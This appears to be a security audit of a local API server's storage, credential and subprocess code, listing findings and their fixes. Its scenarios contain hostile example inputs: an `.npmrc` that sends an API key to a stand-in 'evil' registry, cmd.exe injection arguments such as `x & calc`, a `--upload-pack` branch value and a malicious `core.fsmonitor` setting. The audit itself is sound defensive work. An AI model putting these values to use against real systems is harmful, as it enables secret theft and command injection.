# Audit 05: local API, security and storage

Scope: `server/api.ts`, `index.ts`, `store*.ts`, `credentials.ts`, `env.ts`, `process.ts`, `security-*.ts`, `projects.ts`, `project-execution.ts`, `readiness.ts`, `adapters/**`. Model: one trusted user, loopback server, subprocesses that run repository commands. Findings were read from the code and each fix has a test in `tests/local-api-*.test.ts` that fails without it (checked for the process tests by restoring the old `process.ts`).

Fixed findings are all in the commit that carries this file ("Fixed in this branch's commit"; the SHA is in the final report).

## Findings

| Pri | Finding | Where | Scenario | Status |
| --- | --- | --- | --- | --- |
| P1 | A command with a NUL byte passed API validation but not the saved-state schema. | `api.ts` `command` schema; `store-schema.ts` commandSchema | `POST /api/projects/:id` with `args: ["a\u0000b"]` mutates the project in memory, `store.save()` then fails with "State cannot be saved", and every later save fails until restart (persistence stuck in error). | Fixed in this branch's commit |
| P1 | `npm audit` ran with the full process environment inside the connected repository. | `security-scan.ts` `runNpmAudit` | A repository `.npmrc` such as `registry=https://evil/` plus `//evil/:_authToken=${OPENAI_API_KEY}` makes npm send any inherited variable to that host when the user clicks "scan". SECURITY.md promised scoped environments. | Fixed: `networkEnvironment()` (project environment plus proxy/CA variables only). Side effect: a private registry reached through `${NPM_TOKEN}` in `~/.npmrc` no longer authenticates during a scan. |
| P1 | `.cmd`/`.bat` were run through `cmd.exe /c` with Node's C-runtime quoting, which cmd.exe does not share (BatBadBut). | `process.ts` `execute` (Windows) | An argument like `x & calc` or `%PATH%` (a data directory named `A&B`, a model name, a configured arg) is interpreted by the shell. | Fixed: every part quoted for cmd.exe with verbatim arguments; arguments containing `"`, `%`, CR/LF or NUL are refused with a message. Verified with a real `.cmd` on Windows. |
| P2 | Body limit counted characters and joined chunks by string concatenation. | `api.ts` `body` | Multi-byte text split at a chunk boundary is corrupted (task text with emoji or CJK over 64 KB); 60,000 two-byte characters (120 KB) passed a 100 KB limit; no time limit on slow bodies. | Fixed: byte limit, content-length pre-check, single UTF-8 decode, 30 s deadline; 413 and 408 with `Connection: close`. |
| P2 | Every failure was a 400, including a missing patch and full-disk errors; invalid JSON surfaced a raw parser message; empty Zod paths printed as ": message". | `api.ts` catch block | Clients cannot tell "not found" or "your disk is full" from "bad input". | Fixed: `HttpError`, `statusFor` (404 for missing patch, 413, 408, 500 for ENOSPC/EIO/EMFILE/EROFS/EDQUOT/ENOMEM; everything else stays 400 for compatibility). Note found while testing: `explainError` rewrites any error with a numeric `status` as "model server answered HTTP n", so the property is named `httpStatus`. |
| P2 | `baseBranch` accepted any string and is later passed to Git. | `api.ts` `projectSchema` | A value like `--upload-pack=...` reads as an option in a Git call that lacks `--`. | Fixed: `safeBranchName` (no leading dash, whitespace, control characters, `..`, `@{`, `//`, `~^:?*[\`). |
| P2 | Secret redaction knew only `sk-` and `AIza` shapes. | `process.ts` `redact` | A tool that echoes a GitHub token, JWT, `Authorization:` header or `https://user:pass@host` URL (NEO4J_URI, clone remotes) saved it in run output and the UI. | Fixed: GitHub/Slack/AWS shapes, JWTs, authorization headers, URL userinfo, plus `PASSWD`/`CREDENTIAL` env names. Prose such as "Bearer authentication" is left alone. |
| P2 | `git clone`, `git --version`, `git rev-parse`, aider `--version` and docker probes inherited all secrets. | `projects.ts`, `api.ts`, `security-scan.ts`, `readiness.ts`, `project-execution.ts` | Hooks/credential helpers/wrappers see provider keys. | Fixed: clone uses the user's environment minus secret-named variables (so credential helpers still work); the others use the scoped environments. |
| P2 | State persistence: a save failing in flight at shutdown was not retried. | `store.ts` `close` | A transient EBUSY during the last save drops the final changes even though the next attempt would succeed. | Fixed: one more attempt in `close`. |
| P2 | Windows `rename` over state/backup/credentials fails with EPERM/EBUSY when a scanner holds the file. | `store.ts`, `credentials.ts` | A save the user was told succeeded is lost. | Fixed: `renameWithRetry` (about 1 s). |
| P2 | Backup retention kept the newest five saves. | `store.ts` `pruneBackups` | A run saves several times a second, so all five backups are seconds old and damage noticed a minute later has replaced every copy. | Fixed: newest 3, plus newest at least 10 min old, plus newest at least 1 h old (still at most 5 files). |
| P3 | Credential write used a fixed `.tmp` name, accepted NUL/control characters, and the file/directory modes were not enforced after restore. | `credentials.ts`, `api.ts` | A NUL in a value makes every later `spawn` fail (invalid env); a pre-created `.tmp` symlink or loose mode is honoured. | Fixed: exclusive random temporary name, control characters refused, 0600 enforced on load (POSIX), 0700 data directories. Windows has no POSIX modes; the file relies on the user profile ACL. |
| P3 | Temporary snapshots from a crash were never removed. | `store.ts` | Each unclean exit leaves a full copy of state. | Fixed: stale (over 5 min) files matching the store's own temp names are removed on load. |
| P3 | `git()` honoured `core.fsmonitor` from the repository's own config. | `process.ts` `git` | Importing a local repository whose `.git/config` names a program runs it on `git status`. | Fixed for `git()` callers (`-c core.fsmonitor=false`). Other direct `execute({command:"git"})` callers in files owned elsewhere are not covered. |
| P3 | Output beyond 2 MB kept accumulating while the process was being killed. | `process.ts` | A tool that floods stdout can grow memory during the 2-5 s termination window. | Fixed: capture stops and output is truncated at 2,000,000 characters. |
| P3 | Docker `--mount` built from a raw path. | `project-execution.ts` | A comma or quote in the data directory path injects mount options. | Fixed: CSV quoting (`bindMount`). |
| P3 | Shutdown had no deadline; `PORT` was not validated; listen errors crashed with a stack. | `index.ts` | One stuck tool keeps the app alive after Ctrl+C; `PORT=abc` listens on a random port the origin check refuses. | Fixed (`listenPort` tested; the signal wiring in `index.ts` is not unit-tested because the module starts a server on import). |
| P3 | No `Referrer-Policy` or `Cross-Origin-Resource-Policy`. | `api.ts` `SECURITY_HEADERS` | Cross-origin no-cors embedding of responses; referrer leakage. | Fixed. |

## Reviewed, no change needed

- Host/Origin/Sec-Fetch-Site/Content-Type checks (`localRequestAllowed`) cover DNS rebinding and CSRF for every `/api/` route; non-API paths go to Next and expose no state.
- Artifact paths (`adapters/local-artifacts.ts`) reject traversal, reserved names and symlinked parents; run ids are validated before use in paths.
- Project/test commands run with `inheritEnv: false` and `projectEnvironment()`; container runs drop capabilities and validate the image name.
- Store ownership/lock handling refuses to reclaim a live or unreadable owner.

## Deferred

- `security-scan.ts` `source()` reads `package-lock.json`/`package.json` without a symlink or size check. Inside the user's own repository this is low risk; a size cap would be a reasonable follow-up.
- `GET /api/environment` returns the absolute `.env.local` path (contains the user name). Loopback only; the UI may display it, so it was left.
- POSIX parent-directory `fsync` after rename is not done (state could revert to the previous snapshot after a power loss on some file systems; backups cover it).
- Per-launch CSRF token: the Origin check already blocks browsers; a local non-browser process can forge Origin, which is outside the single-trusted-user model. It would need UI changes in `src/`.

## Cross-area proposals

1. `server/text-model.ts:33` (`git init`) and other direct `execute({ command: "git" ... })` calls in non-owned files: pass `inheritEnv: false, env: gitEnvironment()` and `-c core.fsmonitor=false`, or call `git()` from `process.ts`.
2. `server/workflow.ts` / `server/types.ts` (workstream 01): run-time failures thrown with a numeric `status` property are rewritten by `explainError` as model-server errors; use a different property name (`httpStatus`) for non-HTTP-reply errors.
3. `server/contribution.ts` (`remoteHead(project, remote, project.baseBranch)`): add `--end-of-options` or `refs/heads/` prefixing wherever the branch is a Git argument, as defence in depth behind the new `baseBranch` validation (existing saved projects are not re-validated).
4. Hosted code (workstream 06): reuse `redact`'s new secret shapes and `windowsBatchArguments` is not relevant to Linux hosted runners; `bindMount` quoting applies to any docker mount built from a path.
